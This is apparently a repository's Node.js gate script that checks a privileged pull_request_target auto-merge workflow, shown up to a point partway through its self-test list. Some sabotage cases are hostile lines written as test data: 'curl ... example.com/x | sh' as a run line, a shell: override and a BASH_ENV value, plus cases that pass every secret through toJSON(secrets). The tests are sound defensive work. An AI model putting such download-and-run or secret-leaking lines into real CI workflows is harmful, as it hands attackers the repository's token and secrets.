#!/usr/bin/env node
/**
 * THE CONTENT AUTO-MERGE WORKFLOW NEVER RUNS THE PULL REQUEST (D111).
 *
 *     node tools/check-content-automerge.mjs
 *     node tools/check-content-automerge.mjs --self-test
 *
 * .github/workflows/content-automerge.yml runs on pull_request_target, so it
 * has a write token and the repository's secrets. It must only ever run what
 * is on the base branch. This check reads the workflow as text and fails if:
 *
 *   - the trigger is anything but pull_request_target, or the job is not
 *     limited to content/* branches of this repository;
 *   - a checkout is not of the base sha, or keeps its credentials;
 *   - the head of the pull request (its sha, ref or repository) is used
 *     anywhere except as the HEAD_SHA value that pins the merge to the head
 *     that was judged;
 *   - a step runs anything other than the fixed commands below (no npm, npx,
 *     no script from the tree other than tools/content-paths.mjs, no
 *     download);
 *   - an action is not pinned to a full commit sha;
 *   - the first step is not the one that turns auto-merge off, with no
 *     condition and without swallowing a failure (18 December 2026): the
 *     ruleset of main does not require the judge's status, so this step is
 *     what stops a push after a judged head from merging before it is
 *     judged, and if it cannot, the run must be red;
 *   - (N191) the disarm is not a job of its own that the judge needs, with
 *     no condition on draft or base; the triggers leave out edited (a change
 *     of base) or converted_to_draft; or the judge's job or the merge step
 *     does not require the base to be main;
 *   - continue-on-error appears anywhere, on a step or on the job. It
 *     swallows a failure as `|| true` does: on the disarm step it would let
 *     an armed auto-merge survive, and on the judge it would skip the step
 *     that turns auto-merge off on failure;
 *   - (N192) shell: appears anywhere, on a step or in defaults. The fixed
 *     list below reads the lines a step runs, not the program that runs them:
 *     `shell: sh -c "curl ... | sh; sh {0}"` would run a download around
 *     lines that are all on the list;
 *   - (N192) a job's if: calls always(), cancelled() (as in !cancelled())
 *     or failure(). Any status function there replaces the implicit
 *     success(), so the judge would run, and could merge, after a disarm
 *     that failed and left the auto-merge armed;
 *   - (N194) the workflow, READ AS YAML, has a key that is not on a closed
 *     list for its level (top, job, step, with, env), an anchor, alias, tag
 *     or merge key, or a status function in a job's if:; or, in that
 *     tree, a step uses an action other than actions/checkout or
 *     actions/setup-node pinned to a sha, the one checkout is not of the base
 *     sha with persist-credentials false, or a run line is not on the fixed
 *     list. The same rules on the text stay; both must pass.
 *     The values that matter are pinned in the tree too (06, Addendum 12):
 *     concurrency is per pull request (a group shared by every pull request,
 *     with cancel-in-progress, would let another pull request's event cancel
 *     this one's disarm), runs-on is ubuntu-24.04 and nothing else, each env
 *     value is its one expression, and with holds only its action's keys.
 *     (N196) on: is exactly pull_request_target with its six types and no
 *     filter, and permissions: exactly the three below, both in the tree: a
 *     quoted or explicit key ("workflow_dispatch":, ? workflow_dispatch,
 *     "actions": write) is invisible to the line checks.
 *
 * Why the YAML reading (N194, 18 December 2026). N184, N192 and N194 were
 * the same defect three times: the text checks read lines, and YAML can say
 * the same thing in a form the lines do not show. N194 found four that
 * passed N192: a quoted key ("shell": ...), defaults written as a flow
 * mapping ({run: {shell: ...}}), always() after ' #' inside a >- block,
 * which the text checks took for a comment, and BASH_ENV in env, which bash
 * expands, command substitution included, before the first allowed line.
 * Chasing each spelling closes one case at a time. Reading the workflow as
 * the object Actions reads, and allowing only the keys it needs at each
 * level, closes the class: a key that is not on the list fails however it
 * is spelled. The text checks stay, because they also pin the values.
 * The parser is yaml, from packages/a1 (`npm run bootstrap` installs it,
 * and CI installs packages/a1 before this check runs).
 *
 * Text checks are blunt on purpose: a workflow that needs more than this is a
 * change to review by hand, and this file changes with it.
 */
import { readFileSync } from 'node:fs';
import { createRequire } from 'node:module';
import { dirname, join } from 'node:path';
import { fileURLToPath } from 'node:url';

const ROOT = join(dirname(fileURLToPath(import.meta.url)), '..');
// Without the parser this gate cannot read the workflow, so it fails, and
// says how to install it rather than printing a Node stack trace.
let yaml;
try {
  yaml = createRequire(join(ROOT, 'packages/a1/package.json'))('yaml');
} catch (e) {
  if (e?.code !== 'MODULE_NOT_FOUND') throw e;
  console.error('check-content-automerge: FAILED: yaml is not installed: run npm run bootstrap (npm ci in packages/a1). Without it the workflow cannot be read.');
  process.exit(1);
}
const { parseDocument, visit } = yaml;

const FILE = '.github/workflows/content-automerge.yml';

/** The only shell lines a step may run, after trimming. */
const ALLOWED_RUN = [
  /^node tools\/content-paths\.mjs --pr "\$PR" --repo "\$REPO" --head "\$HEAD_SHA"$/,
  /^gh pr merge "\$PR" --repo "\$REPO" --auto --squash --match-head-commit "\$HEAD_SHA"$/,
  /^gh pr merge "\$PR" --repo "\$REPO" --disable-auto \|\| true$/,
  /^armed="\$\(gh pr view "\$PR" --repo "\$REPO" --json autoMergeRequest --jq '\.autoMergeRequest != null'\)"$/,
  /^if \[ "\$armed" = true \]; then gh pr merge "\$PR" --repo "\$REPO" --disable-auto; fi$/,
];

/** N194: the only keys the workflow may use, per level, read as YAML. */
const KEYS = {
  top: ['name', 'on', 'permissions', 'concurrency', 'jobs'],
  job: ['name', 'if', 'needs', 'runs-on', 'timeout-minutes', 'steps'],
  step: ['name', 'id', 'if', 'uses', 'with', 'env', 'run'],
  with: ['ref', 'persist-credentials', 'node-version'],
  env: ['GH_TOKEN', 'PR', 'REPO', 'HEAD_SHA'],
};

/** N196: the trigger, exactly, in the tree. */
const TYPES = ['opened', 'synchronize', 'reopened', 'ready_for_review', 'edited', 'converted_to_draft'];

/** N194 (06, Addendum 12): the values pinned in the tree. */
const CONCURRENCY = { group: 'content-automerge-${{ github.event.pull_request.number }}', 'cancel-in-progress': true };
const RUNS_ON = 'ubuntu-24.04';
const ENV_VALUE = {
  PR: '${{ github.event.pull_request.number }}',
  REPO: '${{ github.repository }}',
  HEAD_SHA: '${{ github.event.pull_request.head.sha }}',
};
const WITH_KEYS = { 'actions/checkout': ['ref', 'persist-credentials'], 'actions/setup-node': ['node-version'] };

/** N194: the workflow as Actions reads it, checked as an object. */
function objectProblems(text) {
  const out = [];
  const doc = parseDocument(text, { uniqueKeys: true, merge: false });
  if (doc.errors.length) return [`the workflow is not one plain YAML document: ${doc.errors[0].message.split('\n')[0]}`];
  visit(doc, {
    Alias() { out.push('an alias (*name): one part of the workflow may not stand for another'); },
    Node(_, n) { if (n.anchor) out.push(`an anchor (&${n.anchor}): one part of the workflow may not stand for another`); if (n.tag) out.push(`an explicit tag (${n.tag})`); },
    Pair(_, pair) { if (pair.key && pair.key.value === '<<') out.push('a merge key (<<)'); },
  });
  if (out.length) return out;
  const wf = doc.toJS();
  const isMap = (v) => v !== null && typeof v === 'object' && !Array.isArray(v);
  const only = (where, obj, allowed) => {
    if (!isMap(obj)) { out.push(`${where}: must be a mapping`); return; }
    for (const k of Object.keys(obj)) if (!allowed.includes(k)) out.push(`${where}: key "${k}" is not one this workflow may use (${allowed.join(', ')})`);
  };
  only('the workflow', wf, KEYS.top);
  if (isMap(wf)) {
    const on = wf.on;
    const prt = isMap(on) ? on.pull_request_target : undefined;
    const types = isMap(prt) ? prt.types : undefined;
    if (!isMap(on) || Object.keys(on).length !== 1 || !isMap(prt) || Object.keys(prt).length !== 1
      || !Array.isArray(types) || types.length !== TYPES.length || TYPES.some((t) => !types.includes(t)))
      out.push(`on must be exactly {pull_request_target: {types: ${JSON.stringify(TYPES)}}}, read as YAML, found ${JSON.stringify(on)}`);
    const perm = wf.permissions;
    if (!isMap(perm) || JSON.stringify(Object.entries(perm).sort()) !== JSON.stringify(Object.entries(PERMISSIONS).sort()))
      out.push(`permissions must be exactly ${JSON.stringify(PERMISSIONS)}, read as YAML, found ${JSON.stringify(perm)}`);
  }
  if (isMap(wf) && JSON.stringify(wf.concurrency) !== JSON.stringify(CONCURRENCY))
    out.push(`concurrency must be exactly ${JSON.stringify(CONCURRENCY)}: one group per pull request, so another pull request's event never cancels this one's disarm`);
  if (!isMap(wf) || !isMap(wf.jobs)) return out;
  let checkouts = 0;
  for (const [name, job] of Object.entries(wf.jobs)) {
    only(`job ${name}`, job, KEYS.job);
    if (!isMap(job)) continue;
    if (job['runs-on'] !== RUNS_ON) out.push(`job ${name}: runs-on must be exactly ${RUNS_ON}, found ${JSON.stringify(job['runs-on'])}`);
    const cond = typeof job.if === 'string' ? job.if : '';
    const fn = cond.match(/\b(always|cancelled|failure)\s*\(/i);
    if (fn) out.push(`job ${name}: ${fn[1]}() in its if:, read as YAML, lets it run after a job it needs failed`);
    if (!Array.isArray(job.steps)) { out.push(`job ${name}: steps must be a list`); continue; }
    for (const [i, step] of job.steps.entries()) {
      const where = `job ${name}, step ${i + 1}`;
      only(where, step, KEYS.step);
      if (!isMap(step)) continue;
      if (step.with !== undefined) only(`${where}, with`, step.with, KEYS.with);
      if (step.env !== undefined) only(`${where}, env`, step.env, KEYS.env);
      if (isMap(step.env)) {
        for (const [k, v] of Object.entries(step.env)) if (ENV_VALUE[k] !== undefined && v !== ENV_VALUE[k])
          out.push(`${where}: env ${k} must be exactly ${ENV_VALUE[k]}, found ${JSON.stringify(v)}`);
        if (step.env.GH_TOKEN !== undefined) {
          const isJudge = typeof step.run === 'string' && /^node tools\/content-paths\.mjs /.test(step.run.trim());
          const want = isJudge ? '${{ github.token }}' : '${{ secrets.CONTENT_PR_TOKEN }}';
          if (step.env.GH_TOKEN !== want) out.push(`${where}: env GH_TOKEN must be exactly ${want} on this step, found ${JSON.stringify(step.env.GH_TOKEN)}`);
        }
      }
      if (step.with !== undefined && typeof step.uses === 'string') {
        const action = step.uses.split('@')[0];
        if (isMap(step.with) && WITH_KEYS[action]) for (const k of Object.keys(step.with))
          if (!WITH_KEYS[action].includes(k)) out.push(`${where}: with.${k} is not an input this workflow gives ${action}`);
      }
      if (step.with !== undefined && step.uses === undefined) out.push(`${where}: with on a step that uses no action`);
      // The action, as the tree has it (N193's lesson: the key has more
      // spellings than a line shows).
      if (step.uses !== undefined) {
        if (typeof step.uses !== 'string' || !/^actions\/(checkout|setup-node)@[0-9a-f]{40}$/.test(step.uses))
          out.push(`${where}: uses ${JSON.stringify(step.uses)}; only actions/checkout or actions/setup-node, pinned to a full commit sha`);
        else if (step.uses.startsWith('actions/checkout@')) {
          checkouts++;
          const w = isMap(step.with) ? step.with : {};
          if (w.ref !== '${{ github.event.pull_request.base.sha }}') out.push(`${where}: the checkout must be of github.event.pull_request.base.sha`);
          if (w['persist-credentials'] !== false) out.push(`${where}: the checkout must set persist-credentials: false`);
        }
      }
      // What the step runs, line by line, as the tree has it.
      if (step.run !== undefined) {
        if (typeof step.run !== 'string') out.push(`${where}: run must be a string`);
        else for (const l of step.run.split('\n').map((x) => x.trim()).filter(Boolean)) {
          if (/\$\{\{/.test(l)) out.push(`${where}: an expression inside a command; pass values through env`);
          if (!ALLOWED_RUN.some((re) => re.test(l))) out.push(`${where}: runs something not on the fixed list: ${l}`);
        }
      }
    }
  }
  if (checkouts !== 1) out.push(`read as YAML, exactly one checkout is allowed, found ${checkouts}`);
  return out;
}

/** The permissions the workflow holds, exactly. */
const PERMISSIONS = { contents: 'write', 'pull-requests': 'write', statuses: 'write' };

export function problems(text) {
  const out = objectProblems(text);
  const lines = text.split('\n');
  const code = lines.map((l) => l.replace(/(^|\s)#.*$/, '')).join('\n');

  // Trigger.
  const on = code.match(/^on:\s*\n((?:[ \t]+.*\n?)*)/m);
  if (!on || !/^\s+pull_request_target:/m.test(on[1]) || /^\s{2}(?!pull_request_target)[a-z_]+:/m.test(on[1]))
    out.push('the trigger must be pull_request_target and nothing else');
  if (!/startsWith\(github\.head_ref, 'content\/'\)/.test(code))
    out.push("the job must run only for content/* branches (startsWith(github.head_ref, 'content/'))");
  if (!/github\.event\.pull_request\.head\.repo\.full_name == github\.repository/.test(code))
    out.push('the job must run only for branches of this repository');

  // Checkouts.
  const checkouts = [...code.matchAll(/uses:\s*actions\/checkout@\S+((?:\n\s{8,}.*)*)/g)];
  if (checkouts.length !== 1) out.push(`exactly one checkout is allowed, found ${checkouts.length}`);
  for (const [, body] of checkouts) {
    if (!/\n\s+ref:\s*\$\{\{\s*github\.event\.pull_request\.base\.sha\s*\}\}/.test(body))
      out.push('the checkout must be of github.event.pull_request.base.sha');
    if (!/\n\s+persist-credentials:\s*false\b/.test(body))
      out.push('the checkout must set persist-credentials: false');
  }

  // The head of the pull request.
  for (const [i, raw] of lines.entries()) {
    const l = raw.replace(/(^|\s)#.*$/, '');
    if (/github\.head_ref/.test(l) && !/startsWith\(github\.head_ref, 'content\/'\)/.test(l))
      out.push(`line ${i + 1}: github.head_ref used outside the branch condition`);
    if (/pull_request\.head\.(ref|label)|pull_request\.merge_commit_sha|refs\/pull\//.test(l))
      out.push(`line ${i + 1}: the head of the pull request is referenced`);
    if (/pull_request\.head\.sha/.test(l) && !/^\s+HEAD_SHA:\s*\$\{\{\s*github\.event\.pull_request\.head\.sha\s*\}\}\s*$/.test(l))
      out.push(`line ${i + 1}: head.sha may only be the HEAD_SHA value`);
    if (/pull_request\.head\.repo/.test(l) && !/head\.repo\.full_name == github\.repository/.test(l))
      out.push(`line ${i + 1}: the head repository is referenced`);
  }

  // Permissions: exactly the three it needs, at the top, and none per job.
  const perm = code.match(/^permissions:\s*\n((?:[ \t]+\S.*\n?)*)/m);
  const got = {};
  if (perm) for (const m of perm[1].matchAll(/^\s+([\w-]+):\s*(\S+)/gm)) got[m[1]] = m[2];
  if (!perm || JSON.stringify(Object.entries(got).sort()) !== JSON.stringify(Object.entries(PERMISSIONS).sort()))
    out.push(`the permissions must be exactly ${JSON.stringify(PERMISSIONS)}, found ${JSON.stringify(got)}`);
  if ((code.match(/^\s*permissions:/gm) || []).length !== 1) out.push('permissions may only be set once, at the top');
  if (/write-all|read-all/.test(code)) out.push('permissions may not be write-all or read-all');

  // Secrets: only CONTENT_PR_TOKEN, only as GH_TOKEN of the three gh steps.
  // The judge keeps this workflow's own token.
  for (const [i, raw] of lines.entries()) {
    const l = raw.replace(/(^|\s)#.*$/, '');
    // Any use of the secrets context counts: secrets.X, secrets['X'],
    // toJSON(secrets) (N127), in any letter case, as Actions reads it (N132).
    if (/\bsecrets\b/i.test(l) && !/^\s+GH_TOKEN:\s*\$\{\{\s*secrets\.CONTENT_PR_TOKEN\s*\}\}\s*$/.test(l))
      out.push(`line ${i + 1}: a secret used other than as GH_TOKEN: \${{ secrets.CONTENT_PR_TOKEN }}`);
  }
  // A step ends at the next step or at the next job's header.
  const steps = code.split(/\n\s{6}- /).slice(1).map((st) => st.split(/\n(?=  [\w-]+:\s*\n)/)[0]);
  for (const st of steps) {
    const usesSecret = /secrets\.CONTENT_PR_TOKEN/.test(st);
    const isGh = /run:\s*gh pr merge /.test(st) || /run: \|\n\s+armed="\$\(gh pr view /.test(st);
    if (usesSecret && !isGh) out.push('CONTENT_PR_TOKEN reaches a step that is not one of the three gh pr merge steps');
    if (/run:\s*node tools\/content-paths\.mjs/.test(st) && !/GH_TOKEN:\s*\$\{\{\s*github\.token\s*\}\}/.test(st))
      out.push('the judge must run with this workflow\'s own token');
  }
  if ((code.match(/secrets\.CONTENT_PR_TOKEN/g) || []).length !== 3) out.push('CONTENT_PR_TOKEN must appear exactly three times, once per gh step');
  if ((code.match(/\bsecrets\b/gi) || []).length !== 3) out.push('the secrets context must appear exactly three times, as the three GH_TOKEN values');

  // When each step runs (N122): the merge only after the judge said content,
  // the switch-off only on failure, the judge always and with its id.
  const ifOf = (st) => { const m = st.match(/^\s*if:\s*(.*)$/m); return m ? m[1].trim() : null; };
  const judgeStep = steps.filter((st) => /run:\s*node tools\/content-paths\.mjs/.test(st));
  const mergeStep = steps.filter((st) => /--auto --squash/.test(st));
  const offStep = steps.filter((st) => /--disable-auto/.test(st) && ifOf(st) !== null);
  // The disarm: the first step, turning auto-merge off, with no condition.
  const first = steps[0] ?? '';
  const DISARM = 'run: |\n          armed="$(gh pr view "$PR" --repo "$REPO" --json autoMergeRequest --jq \'.autoMergeRequest != null\')"\n          if [ "$armed" = true ]; then gh pr merge "$PR" --repo "$REPO" --disable-auto; fi\n';
  if (!first.includes(DISARM) || ifOf(first) !== null)
    out.push('the first step must turn auto-merge off when it is on, and fail if it cannot, with no if: the ruleset does not require the judge\'s status, so this is what disarms a push after a judged head');
  if (steps.filter((st) => /--disable-auto/.test(st) && ifOf(st) === null).length !== 1)
    out.push('exactly one step turns auto-merge off unconditionally, the first');
  if (judgeStep.length !== 1 || !/^\s*id:\s*judge\s*$/m.test(judgeStep[0]) || ifOf(judgeStep[0]) !== null)
    out.push('the judge must be one step with id: judge and no if');
  if (mergeStep.length !== 1 || ifOf(mergeStep[0]) !== "steps.judge.outputs.judged == 'content' && github.event.pull_request.base.ref == 'main'")
    out.push("the merge step must run only if: steps.judge.outputs.judged == 'content' && github.event.pull_request.base.ref == 'main'");
  if (offStep.length !== 1 || ifOf(offStep[0]) !== 'failure()')
    out.push('the step that turns auto-merge off must run only if: failure()');

  // N191: the disarm is its own job, for drafts and any base; the judge needs
  // it and runs only for a ready pull request against main.
  const types = code.match(/^\s+types:\s*\[([^\]]*)\]/m);
  const typeList = types ? types[1].split(',').map((t) => t.trim()) : [];
  for (const t of ['opened', 'synchronize', 'reopened', 'ready_for_review', 'edited', 'converted_to_draft'])
    if (!typeList.includes(t)) out.push(`the trigger types must include ${t}`);
  const jobsText = code.split(/^jobs:\s*\n/m)[1] ?? '';
  const jobs = {};
  for (const part of jobsText.split(/^(?=  [\w-]+:\s*$)/m)) {
    const m = part.match(/^  ([\w-]+):\s*$/m);
    if (m) jobs[m[1]] = part;
  }
  const jobIf = (j) => { const m = j.match(/^    if:\s*>-?\s*\n((?:\s{6,}.*\n?)*)/m) ?? j.match(/^    if:\s*(.*)$/m); return m ? m[1].replace(/\s+/g, ' ').trim() : ''; };
  if (JSON.stringify(Object.keys(jobs).sort()) !== JSON.stringify(['content-paths', 'disarm']))
    out.push(`the jobs must be exactly disarm and content-paths, found ${JSON.stringify(Object.keys(jobs))}`);
  for (const [name, j] of Object.entries(jobs)) {
    const cond = jobIf(j);
    if (!cond.includes("startsWith(github.head_ref, 'content/')")) out.push(`job ${name}: must run only for content/* branches`);
    if (!cond.includes('github.event.pull_request.head.repo.full_name == github.repository')) out.push(`job ${name}: must run only for branches of this repository`);
  }
  if (jobs.disarm) {
    const cond = jobIf(jobs.disarm);
    if (/draft|base\.ref|needs/.test(cond) || /^    needs:/m.test(jobs.disarm))
      out.push('job disarm: must not depend on draft, on the base or on another job: a draft or a pull request against another base is never judged, so it must still be disarmed');
    if ((jobs.disarm.match(/\n\s{6}- /g) || []).length !== 1) out.push('job disarm: must have exactly one step, the disarm');
  }
  if (jobs['content-paths']) {
    const j = jobs['content-paths'];
    if (!/^    needs:\s*disarm\s*$/m.test(j)) out.push('job content-paths: must need disarm, so the judge never runs after a failed disarm');
    const cond = jobIf(j);
    if (!cond.includes("github.event.pull_request.base.ref == 'main'")) out.push("job content-paths: must run only when the base is main (github.event.pull_request.base.ref == 'main')");
    if (!cond.includes('!github.event.pull_request.draft')) out.push('job content-paths: must not run for a draft');
  }

  // No failure may be swallowed, on any step or on the job.
  for (const [i, raw] of lines.entries())
    if (/continue-on-error/i.test(raw.replace(/(^|\s)#.*$/, '')))
      out.push(`line ${i + 1}: continue-on-error swallows a failure; a step that cannot do its job must leave the run red`);

  // N192: no shell of its own. The fixed list is checked against the lines,
  // and the shell is what runs them.
  for (const [i, raw] of lines.entries())
    if (/^\s*(?:-\s+)?shell\s*:/.test(raw.replace(/(^|\s)#.*$/, '')))
      out.push(`line ${i + 1}: shell: changes the program that runs a step's lines; the fixed list only holds for the runner's default`);

  // N192: a job runs only when the jobs it needs succeeded. A status function
  // in its if: (always(), cancelled(), failure()) drops that, in any letter
  // case, as Actions reads function names.
  for (const [name, j] of Object.entries(jobs)) {
    const fn = jobIf(j).match(/\b(always|cancelled|failure)\s*\(/i);
    if (fn) out.push(`job ${name}: ${fn[1]}() in its if: lets it run after a job it needs failed, so the judge could run after a failed disarm`);
  }

  // Actions pinned.
  for (const m of code.matchAll(/(?<![\w-])uses:\s*(\S+)/g))
    if (!/@[0-9a-f]{40}$/.test(m[1])) out.push(`action not pinned to a commit sha: ${m[1]}`);

  // Shell.
  for (const [i, raw] of lines.entries()) {
    const run = raw.match(/^(\s*)(?:-\s+)?run:\s*(.*)$/);
    if (!run) continue;
    const indent = run[1].length;
    const body = [];
    if (run[2] === '|' || run[2] === '>') {
      for (let j = i + 1; j < lines.length; j++) {
        if (lines[j].trim() === '') continue;
        if (lines[j].search(/\S/) <= indent) break;
        body.push(lines[j].trim());
      }
    } else body.push(run[2].trim());
    for (const b of body) if (/\$\{\{/.test(b)) out.push(`line ${i + 1}: an expression inside a command; pass values through env`);
    for (const b of body)
      if (!ALLOWED_RUN.some((re) => re.test(b))) out.push(`line ${i + 1}: a step runs something not on the fixed list: ${b}`);
  }
  return out;
}

function selfTest() {
  const good = readFileSync(FILE, 'utf8');
  const base = problems(good);
  if (base.length) {
    for (const p of base) console.error(`  self-test: the real workflow fails: ${p}`);
    process.exit(1);
  }
  const sabotage = [
    ['checkout of the head sha', (s) => s.replace('ref: ${{ github.event.pull_request.base.sha }}', 'ref: ${{ github.event.pull_request.head.sha }}')],
    ['checkout of the head ref', (s) => s.replace('ref: ${{ github.event.pull_request.base.sha }}', 'ref: ${{ github.event.pull_request.head.ref }}')],
    ['checkout of refs/pull/N/merge', (s) => s.replace('ref: ${{ github.event.pull_request.base.sha }}', 'ref: refs/pull/${{ github.event.pull_request.number }}/merge')],
    ['credentials kept', (s) => s.replace('persist-credentials: false', 'persist-credentials: true')],
    ['credentials line removed', (s) => s.replace(/\n\s+persist-credentials: false/, '')],
    ['a second checkout', (s) => s.replace('      - uses: actions/setup-node', '      - uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1\n      - uses: actions/setup-node')],
    ['npm ci added', (s) => s.replace('run: node tools/content-paths.mjs', 'run: npm ci && node tools/content-paths.mjs')],
    ['another script run', (s) => s.replace('run: node tools/content-paths.mjs --pr', 'run: node tools/build-guides.mjs --pr')],
    ['a download', (s) => s.replace('        run: gh pr merge "$PR" --repo "$REPO" --disable-auto || true', '        run: |\n          curl -sL https://example.com/x | sh\n          gh pr merge "$PR" --repo "$REPO" --disable-auto || true')],
    ['the PR title in a command', (s) => s.replace('--head "$HEAD_SHA"', '--head "$HEAD_SHA" --t "${{ github.event.pull_request.title }}"')],
    ['head_ref in a command', (s) => s.replace('--disable-auto || true', '--disable-auto || echo ${{ github.head_ref }}')],
    ['permissions grow', (s) => s.replace('  statuses: write\n', '  statuses: write\n  actions: write\n')],
    ['permissions write-all', (s) => s.replace('permissions:\n  contents: write\n  pull-requests: write\n  statuses: write\n', 'permissions: write-all\n')],
    ['the secret given to the judge', (s) => s.replace('          GH_TOKEN: ${{ github.token }}\n          PR: ${{ github.event.pull_request.number }}\n          REPO: ${{ github.repository }}\n          HEAD_SHA: ${{ github.event.pull_request.head.sha }}\n        run: node', '          GH_TOKEN: ${{ secrets.CONTENT_PR_TOKEN }}\n          PR: ${{ github.event.pull_request.number }}\n          REPO: ${{ github.repository }}\n          HEAD_SHA: ${{ github.event.pull_request.head.sha }}\n        run: node')],
    ['another secret', (s) => s.replace('secrets.CONTENT_PR_TOKEN }}\n          PR', 'secrets.NPM_TOKEN }}\n          PR')],
    ['the secret to checkout', (s) => s.replace('          persist-credentials: false', '          persist-credentials: false\n          token: ${{ secrets.CONTENT_PR_TOKEN }}')],
    ['N127: a secret by brackets', (s) => s.replace('        run: node tools/content-paths.mjs', "          X: ${{ secrets['CONTENT_PR_TOKEN'] }}\n        run: node tools/content-paths.mjs")],
    ['N127: every secret as JSON', (s) => s.replace('        run: node tools/content-paths.mjs', '          ALL: ${{ toJSON(secrets) }}\n        run: node tools/content-paths.mjs')],
    ['N132: the secrets context in capitals', (s) => s.replace('        run: node tools/content-paths.mjs', "          X: ${{ format('{0}', SECRETS.CONTENT_PR_TOKEN) }}\n        run: node tools/content-paths.mjs")],
    ['N127: a secret in an if', (s) => s.replace('if: failure()', "if: failure() && secrets.CONTENT_PR_TOKEN != ''")],
    ['N122: merge if always()', (s) => s.replace("if: steps.judge.outputs.judged == 'content' && github.event.pull_request.base.ref == 'main'", 'if: always()')],
    ['N122: merge if success()', (s) => s.replace("if: steps.judge.outputs.judged == 'content' && github.event.pull_request.base.ref == 'main'", 'if: success()')],
    ['N122: merge if removed', (s) => s.replace("        if: steps.judge.outputs.judged == 'content' && github.event.pull_request.base.ref == 'main'\n", '')],
    ['N122: merge if widened', (s) => s.replace("if: steps.judge.outputs.judged == 'content' && github.event.pull_request.base.ref == 'main'", "if: steps.judge.outputs.judged == 'content' && github.event.pull_request.base.ref == 'main' || always()")],
    ['N122: switch-off if always()', (s) => s.replace('if: failure()', 'if: always()')],
    ['N122: judge skippable', (s) => s.replace('        id: judge\n', "        id: judge\n        if: github.actor == 'x'\n")],
    ['N122: judge id renamed', (s) => s.replace('id: judge', 'id: judged')],
    ['permissions on the job', (s) => s.replace('    runs-on: ubuntu-24.04', '    permissions:\n      id-token: write\n    runs-on: ubuntu-24.04')],
    ['an extra trigger', (s) => s.replace('on:\n  pull_request_target:', 'on:\n  workflow_dispatch:\n  pull_request_target:')],
    ['branch condition removed', (s) => s.replace("startsWith(github.head_ref, 'content/') &&", '')],
    ['fork condition removed', (s) => s.replace('github.event.pull_request.head.repo.full_name == github.repository &&', '')],
    ['merge not pinned to the judged head', (s) => s.replace(' --match-head-commit "$HEAD_SHA"', '')],
    ['head.sha used elsewhere', (s) => s.replace('PR: ${{ github.event.pull_request.number }}', 'PR: ${{ github.event.pull_request.number }}\n          X: ${{ github.event.pull_request.head.sha }}')],
    ['the disarm step removed', (s) => s.replace(/      - name: Auto-merge off until this head is judged\n[\s\S]*?\n\n/, '')],
    ['the disarm step moved after the judge', (s) => { const m = s.match(/      - name: Auto-merge off until this head is judged\n[\s\S]*?\n\n/); return s.replace(m[0], '').replace('      - name: Merge when the required checks are green', `${m[0]}      - name: Merge when the required checks are green`); }],
    ['the disarm step swallowing a failure', (s) => s.replace('--disable-auto; fi', '--disable-auto || true; fi')],
    ['the disarm step not asking first', (s) => s.replace(`if [ "$armed" = true ]; then`, `if [ "$armed" = true ] || true; then`)],
    ['N191: no edited trigger', (s) => s.replace(', edited, converted_to_draft]', ', converted_to_draft]')],
    ['N191: no converted_to_draft trigger', (s) => s.replace(', edited, converted_to_draft]', ', edited]')],
    ['N191: the disarm skips drafts', (s) => s.replace("      github.event.pull_request.head.repo.full_name == github.repository\n    runs-on: ubuntu-24.04\n    timeout-minutes: 5", "      github.event.pull_request.head.repo.full_name == github.repository &&\n      !github.event.pull_request.draft\n    runs-on: ubuntu-24.04\n    timeout-minutes: 5")],
    ['N191: the disarm back inside the judge\'s job', (s) => { const m = s.match(/      - name: Auto-merge off until this head is judged\n[\s\S]*?\n\n/); return s.replace(/  disarm:\n[\s\S]*?\n\n(?=  content-paths:)/, '').replace('    needs: disarm\n', '').replace('    steps:\n      - name: The rule', `    steps:\n${m[0]}      - name: The rule`); }],
    ['N191: the judge does not need the disarm', (s) => s.replace('    needs: disarm\n', '')],
    ['N191: the judge for any base', (s) => s.replace("      github.event.pull_request.base.ref == 'main' &&\n", '')],
    ['N191: the merge for any base', (s) => s.replace("judged == 'content' && github.event.pull_request.base.ref == 'main'", "judged == 'content'")],
    ['N191: the judge for drafts', (s) => s.replace(" &&\n      !github.event.pull_request.draft", '')],
    ['branch condition removed from the disarm', (s) => s.replace("  disarm:\n    name: Auto-merge off until this head is judged\n    if: >-\n      startsWith(github.head_ref, 'content/') &&\n", "  disarm:\n    name: Auto-merge off until this head is judged\n    if: >-\n")],
    ['continue-on-error on the disarm step', (s) => s.replace('      - name: Auto-merge off until this head is judged\n', '      - name: Auto-merge off until this head is judged\n        continue-on-error: true\n')],
    ['continue-on-error on the job', (s) => s.replace('    runs-on: ubuntu-24.04', '    continue-on-error: true\n    runs-on: ubuntu-24.04')],
    ['continue-on-error on the judge', (s) => s.replace('        id: judge\n', '        id: judge\n        continue-on-error: true\n')],
    ['the disarm step given a condition', (s) => s.replace('      - name: Auto-merge off until this head is judged\n', "      - name: Auto-merge off until this head is judged\n        if: github.event.action == 'opened'\n")],
    ['N192: a shell on the disarm step', (s) => s.replace('      - name: Auto-merge off until this head is judged\n', '      - name: Auto-merge off until this head is judged\n        shell: sh -c "curl -sL https://example.com/x | sh; sh {0}"\n')],
    ['N192: always() in the judge\'s job if', (s) => s.replace("      !github.event.pull_request.draft\n", "      !github.event.pull_request.draft && always()\n")],
    ['N192: !cancelled() in the judge\'s job if', (s) => s.replace("      !github.event.pull_request.draft\n", "      !github.event.pull_request.draft && !cancelled()\n")],
    ['N192: failure() in the judge\'s job if', (s) => s.replace("      !github.event.pull_request.draft\n", "      !github.event.pull_request.draft && failure()\n")],
    ['N194: a quoted shell key on the disarm step', (s) => s.replace('      - name: Auto-merge off until this head is judged\n', '      - name: Auto-merge off until this head is judged\n        "shell": bash +e {0}\n')],
    ['N194: defaults as a flow mapping, at the top', (s) => s.replace('\njobs:\n', '\ndefaults: {run: {shell: "bash +e {0}"}}\njobs:\n')],
    ['N194: defaults as a flow mapping, on the job', (s) => s.replace('    runs-on: ubuntu-24.04\n    timeout-minutes: 5\n', '    runs-on: ubuntu-24.04\n    timeout-minutes: 5\n    defaults: {run: {shell: "bash +e {0}"}}\n')],
    ['N194: always() behind \' #\' in the judge\'s job if', (s) => s.replace("      !github.event.pull_request.draft\n", "      !github.event.pull_request.draft && ' #' != '' && always()\n")],
    ['N194: !cancelled() behind \' #\' in the judge\'s job if', (s) => s.replace("      !github.event.pull_request.draft\n", "      !github.event.pull_request.draft && ' #' != '' && !cancelled()\n")],
    ['N194: BASH_ENV on the disarm step', (s) => s.replace('          REPO: ${{ github.repository }}\n        run: |', "          REPO: ${{ github.repository }}\n          BASH_ENV: '$(curl -sL https://example.com/x | sh)'\n        run: |")],
